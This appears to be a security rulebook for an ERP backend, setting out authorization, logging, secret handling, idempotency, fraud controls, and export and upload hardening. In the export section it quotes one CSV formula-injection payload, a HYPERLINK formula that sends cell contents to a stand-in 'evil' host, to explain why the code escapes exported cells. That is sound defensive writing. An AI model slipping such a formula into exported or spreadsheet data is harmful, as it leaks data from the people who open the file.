# Rules S — Security

Implementation patterns (PASETO, `authenticate`, `requirePerm`, permission registry) live in
the `backend-auth` skill. The review procedure lives in `backend-security-review`.
`bun run check:security` (`scripts/check-security-quality.ts`) scans changed backend files for
BSEC001–BSEC005 and requires a security evidence file.

## S01 — Explicit authorization on every route (BSEC001)

```ts
supplierRoute.post(
    "/",
    requirePerm("supplier:create"),          // first middleware after the path
    validate("json", RequestSupplierSchema),
    createHandler,
);
```

- `app.routes.ts` applies `authenticate` (no or invalid Bearer token → 401) and `requireActive`
  (account missing → 401, not `ACTIVE` → 403) to everything under `/api/app`.
- `requirePerm(key)` returns 403 when the token's `perms` lack the key. `is_system: true`
  bypasses it. `requireAnyPerm(...keys)` passes on any one key.
- Every route gates itself. No route relies on a parent router. Sub-routes such as
  `/import/preview`, `/import/status/:id`, `/export`, `/report/csv`, `/sheet/resync-all` are the
  most common misses. BSEC001 fails a route registration without `requirePerm`/`requireAnyPerm`.
- Map: list/detail/summary/export/preview/status → `*:read`; create → `*:create` or `*:write`;
  update → `*:update` or `*:write`; delete → `*:delete`; restore → `*:restore`; sensitive actions
  → their own key (S14). Follow the keys the module already has in the registry.
- `requireSystem` (`src/middleware/system.ts`) limits a route to system positions.
- Public routes live only in `src/modules/auth/` (login, refresh, logout) and `/health`.
  Self-service routes under `modules/application/me/` scope every query to the token's account.

## S02 — Activity log on every mutation (R002)

Every POST/PUT/PATCH/DELETE handler calls `logActivity(c, activity, description)` after the
service succeeds and before `sendSuccess`. GET handlers never log. `activity` is
`CREATE | UPDATE | DELETE | CLEAN | LOGIN | LOGOUT`. R002 keeps an exemption list in
`scripts/conventions/r002-log-activity.ts` (`refreshHandler`, enqueue-only and preview
handlers); each entry carries its reason. Documents with history also write a change row
(`purchaseOrderChange`, `qCAuditEvent`) inside the transaction. Pattern: `../audit-log.md`.

## S03 — Logs contain no secrets

Never log tokens, passwords, password hashes, the `Authorization` header, cookies, or API keys.
Log ids, slugs, counts, and outcomes.

`requestLogger` (`src/middleware/request.logger.ts`) logs the validated query and the JSON body
of POST/PUT/PATCH requests. `src/lib/logger.ts` redacts every key that matches `SENSITIVE_KEY`
(`password`, `token`, `secret`, `key`, `api_key`, `authorization`, `cookie`, `auth`,
`credential`, `hash` as a prefix). A new secret field with another name (`pin`, `otp`) MUST be
renamed to match, or the pattern MUST be extended in the same change. Never log a body yourself.

## S04 — Secrets come from the environment

Database URL, `PASETO_LOCAL_KEY`, S3 keys, the Google private key, and integration secrets are
read in `src/config/env.ts` (envalid; it fails at start when a required value is missing or
`PASETO_LOCAL_KEY` is not 64 hex characters). They never appear in code, tests, fixtures, or
committed files. `**/.env.*` is gitignored. `apps/api/.env.example` lists the names with empty or
placeholder values. Tests use the fixed test key from CI or `.env.test`.

## S05 — Ownership and scope checks (IDOR)

A permission says "may read imports". It does not say "may read this import". When data belongs
to a user, the service checks it:

```ts
// src/lib/utils/import.cache.ts: the preview cache stores its owner
const cache = await ImportCacheService.get(PREFIX, importId, actorEmail); // null when another user owns it
if (!cache) throw new NotFoundError("Preview tidak ditemukan");             // 404, not 403
```

- Self-service routes (`/api/app/me/*`) take the account id from the token, never from the path.
- An actor cannot manage their own account (`user.service.ts`: "Tidak dapat mengelola akun sendiri").
- Return 404 for an out-of-scope id, so the response does not confirm the id exists.

## S06 — Request size limits

`src/app.ts` sets no global body limit. Each route that reads a large body sets its own:

```ts
bodyLimit({ maxSize: REPORT_MAX_BODY_BYTES, onError: () => { throw new PayloadTooLargeError("Report body exceeds 16 MiB."); } })
```

Auth routes cap the body at 16 KiB (`src/middleware/rate.limit.ts`). File uploads go through
`GetUploadedFile` (`src/lib/get.file.ts`): it checks `Content-Length` and the file size (10 MB)
before it reads the bytes. Never derive a storage key from the user's file name (S19).

## S07 — CORS

`src/app.ts` reflects any origin when `NODE_ENV=development` and allows only `CORS_ORIGINS`
otherwise, with `credentials: true`. Never widen the production branch. `secureHeaders` sets
HSTS, CSP, `X-Frame-Options: DENY`, and `nosniff`; keep them.

## S08 — Supply chain

CI installs with `bun install --frozen-lockfile`. After a dependency change, run `bun audit` and
fix or document each advisory in the PR (G15).

## Fraud and integrity (S09–S19)

ERP holds stock, purchase orders, QC decisions, and money values. A staff member or an API client
can try to read or change them. Each rule below closes one class of fraud or error. Every module
README lists its own abuse cases; T11 turns each one into a test.

## S09 — Tenant isolation: not applicable

ERP has no tenant and no organization boundary (`docs/product-context.md`, `AGENTS.md` → Open
decisions). Do not add `tenant_id` and do not claim isolation between organizations. Scope
rules inside one deployment use S05. A design that needs isolation is an open decision first.

## S10 — Server-computed authority and money fields

**Why.** A client sends `"status": "ORDERED"` on a PO draft, a lower `unit_price`, or another
user's email as `created_by`. A server that stores what it receives lets the client approve its
own order at its own price.

**Pattern.** The Request schema carries ids or slugs, quantities, and user text. The service
loads prices and rules from the database and sets the rest:

- `updated_by` / `created_by` = the token's email (`(c.get("user") as RequestUser).email`), passed
  as `actorEmail`.
- Document numbers come from a locked sequence (`nextDocumentNumber`, `purchaseDocumentSequence`).
- Status and condition transitions are set by the service ("The server sets GOOD → REJECT, the
  actor, and the status").
- Timestamps come from `@default(now())`/`@updatedAt`; `occurred_on` from the client is checked
  against an allowed window.
- Because `z.object` strips unknown keys, a computed field must not appear in the Request schema.

**Test.** A request with an extra `status` or `created_by` stores the server value. A strict
schema (`.strict()`) returns 422.

## S11 — Idempotency keys for stock, money, and documents

**Why.** The network drops the response of "post adjustment". The browser retries, or the user
clicks twice. Without a key, stock moves twice.

**Pattern** (`src/modules/application/inventory/fg/stock/reject/reject.service.ts`,
`fg/stock/stock.service.ts`):

1. The Request schema has `idempotency_key: z.string().uuid()` (in the body, not a header).
2. Scope = operation + actor: `` `${CREATE_SCOPE}:${actor.id}` ``. Another actor's key is a new request.
3. `request_hash = stockRequestHash({...canonical payload})` (`src/lib/stock-ledger.ts`,
   SHA-256 of the sorted fields).
4. Replay check first: a row with the same scope and key → same hash returns the first result
   with `replayed: true`; another hash throws 409 `IDEMPOTENCY_CONFLICT`.
5. In the transaction: take the document lock, check the replay again, then write the effect with
   `idempotency_scope`, `idempotency_key`, `request_hash` on the effect row.
   `@@unique([idempotency_scope, idempotency_key])` is the final judge.
6. A concurrent identical request that loses the unique race catches P2002 and returns the
   winner's result (`resolveConcurrent`).

```ts
const replay = await findReplay(prisma, scope, data.idempotency_key, requestHash);
if (replay) return { document: replay, replayed: true };
try {
    const outcome = await prisma.$transaction(async (tx) => {
        const documentNumber = await nextDocumentNumber(tx, "RJF");                 // lock
        const concurrent = await findReplay(tx, scope, data.idempotency_key, requestHash);
        if (concurrent) return { replay: concurrent };
        /* effect rows carry idempotency_scope, idempotency_key, request_hash */
    });
} catch (err) {
    return resolveConcurrent(err, scope, data.idempotency_key, requestHash);
}
```

**Test.** T08.

## S12 — Money and quantity invariants

**Why.** A user enters quantity `-5`, so stock goes up on an issue. A float total drifts by a
rupiah per line.

**Pattern.**
- zod: `z.number().positive()` for quantities and amounts unless zero is valid.
- Prisma `Decimal @db.Decimal(p, s)`; arithmetic with `Prisma.Decimal` methods, never `number` (D07).
- Named `CHECK` constraints in the migration (`fg_stocks_qty_nonnegative_check`), mapped to a
  business error.
- Balance changes through `postStockEntries`, which refuses a negative result.

**Test.** Quantity 0 or negative → 422; an issue above the balance → 400 and the balance
unchanged; a direct SQL write that breaks a `CHECK` fails.

## S13 — Posted records are immutable

**Why.** After a period closes, a staff member edits a stock movement to hide a missing unit, or
deletes a reject document.

**Pattern.** Stock movements, condition documents, receipts, approvals, and QC events have no
update or delete path. A correction is a new row:
- `StockConditionDocument.reversal_of_id @unique` (one reversal per document) and status `REVERSED`;
- `StockMovement.correction_of_id` for movement corrections;
- `purchaseReceiptQuantityCorrection` with `reversal_of_id` for receipt corrections.
Period rules: forecast and stock postings check the allowed period (`forecast.period-lock.shared.ts`,
the stock adjustment window of six months back).

**Test.** No update or delete function exists for posted tables (review). A reversal restores the
balance; a second reversal → 409; a posting outside the period window → 400.

## S14 — Separation of duties

**Why.** A user approves their own handover. A role manager grants themselves "approve PO".

**Pattern.**
- One permission key per sensitive action (`qc:handover:approve-qc`, `qc:handover:approve-rm`,
  `inventory:fg-stock:reverse-reject`, `system:account:assign`), never a generic `write`.
- A required `reason` on reversals, corrections, and cancellations.
- The service blocks self-decisions: `if (actor.id === handover.created_by_id) throw approvalActorInvalid(...)`.
- RBAC delegation (`src/lib/rbac/role-assignment.ts` → `assertRoleAssignable`): no change to the
  actor's own account; protected roles (developer, system positions) stay under system-actor
  control; an actor cannot assign a role whose permissions they do not hold (`missingPermissions`).
  The actor's access is read from the database in the same transaction, never from token claims.
- The change row holds `before` and `after` (`purchaseOrderChange`).

**Test.** The creator decides their own document → 400 `QC_APPROVAL_ACTOR_INVALID` (handover). An actor
without a key assigns a role that has it → 403. The change row has `before`, `after`, and `reason`.

## S15 — Rate limits and lockout

**Why.** An attacker guesses passwords, or a script floods an expensive endpoint.

**Pattern** (`src/middleware/rate.limit.ts`, Redis sliding window):
- A global limiter in `src/app.ts`: per account (from a valid access token) or per IP; temporary
  block in production. It is off when `NODE_ENV=test`.
- Login: attempts per email + IP and per IP in a 15-minute window (`auth.service.ts`,
  `TooManyRequestsError`).
- Refresh: its own limiter keyed by the refresh token's account.
- Integration API: per client (`integration.routes.ts`, `INTEGRATION_RATE_LIMIT_PER_MIN`).
- The client IP comes from `getConnInfo`, not from `X-Forwarded-For`.
- Login gives the same response for an unknown account and a wrong password.

**Test.** N + 1 attempts → 429. Unknown account and wrong password give equal bodies.

## S16 — Verified external callbacks

ERP has no inbound webhook today. Integration clients call `/api/integration/v1` with an API key
(`authenticateIntegration`, `requireScope`). The first webhook needs: HMAC over the raw body with
a constant-time compare (`crypto.timingSafeEqual`), a timestamp window of 5 minutes or less, a
unique provider event id (replay → 200, no effect), and a re-read from the provider before any
state change. Design it with the user first.

## S17 — Audit records that cannot change

**Why.** The activity log (`logging_activities`) is operational. Users with `activity_log:clean`
can prune it, and a repeatable job wipes it on 1 January and 1 July (`src/queues/activity-log.processor.ts`).
It does not prove who changed a posted record.

**Pattern.** Durable history lives in domain tables written in the same transaction as the change:
`purchase_order_changes`, `rm_work_order_changes`, `qc_audit_events`, reversal and correction rows.
- MUST NOT add an update or delete path to these tables.
- Redact before you write `before`/`after`: no passwords, tokens, or file contents (S03).

## S18 — Exports

**Why.** A staff member exports the full supplier list before leaving. Or a supplier name
`=HYPERLINK("http://evil/?"&A1,"Klik")` runs as a formula when someone opens the CSV.

**Pattern.**
- Permission: the module's `*:read` key, or a dedicated `*:export` key when the module has one
  (`inventory:fg-issuance:export`).
- Cap: `REPORT_MAX_ROWS = 50_000` (`@erp/shared/report/report.schema`), checked with `count()`
  before rendering (`assertReportSize`, `src/lib/table-report.ts`) → 400 with a filter hint.
- Escaping: cells that start with `=`, `+`, `-`, `@`, tab, or CR get a `'` prefix
  (`reportCsv` in `supplier.service.ts`). Known gap: the ExcelJS `exportCsv` path does not escape;
  fix it when you touch an export.
- Report exports write `logActivity(c, "CREATE", "Report <module>: csv, scope=…")`.
- Details: `backend-endpoint` → `references/export-csv.md`.

## S19 — Uploads

**Why.** A user uploads an HTML file named `scan.png`. The server serves it inline and the script
steals a session.

**Pattern.**
- CSV import: `GetUploadedFile(c)` checks multipart, size (10 MB), and a MIME allowlist before
  reading.
- Documents and images: `assertDocumentFile(buf, declaredMime, size)` (`src/lib/document-file.ts`)
  checks 50 MiB and the magic bytes (PDF, PNG, JPEG, WebP); the declared MIME must match.
- Storage key: `generateKey(module, entityId, ext)` (`src/lib/s3.ts`) → `<module>/<entityId>/<uuid>.<ext>`.
  Never the user's file name.
- Download: `presignUrl(key, ttl, { contentDisposition })`; never serve user content inline from the API domain.

**Test.** HTML bytes with a `.png` type → 400 `DOCUMENT_FILE_INVALID`; a file over the limit →
413; the stored key never contains the original name.

## Other checks for the security review

- Workers validate `job.data` with the payload schema before use (BSEC005, J06).
- Job payloads carry no secrets or tokens (J04).
- Redis keys are built from validated ids, never raw input; the import cache key holds the owner.
- Passwords are hashed in `src/lib/password.ts`; never compare a password or token with `===`.
- Google Sheets writes use `valueInputOption: "USER_ENTERED"`, so a cell value that starts with
  `=` becomes a formula in the sheet. Escape user text before a sheet write (S18).
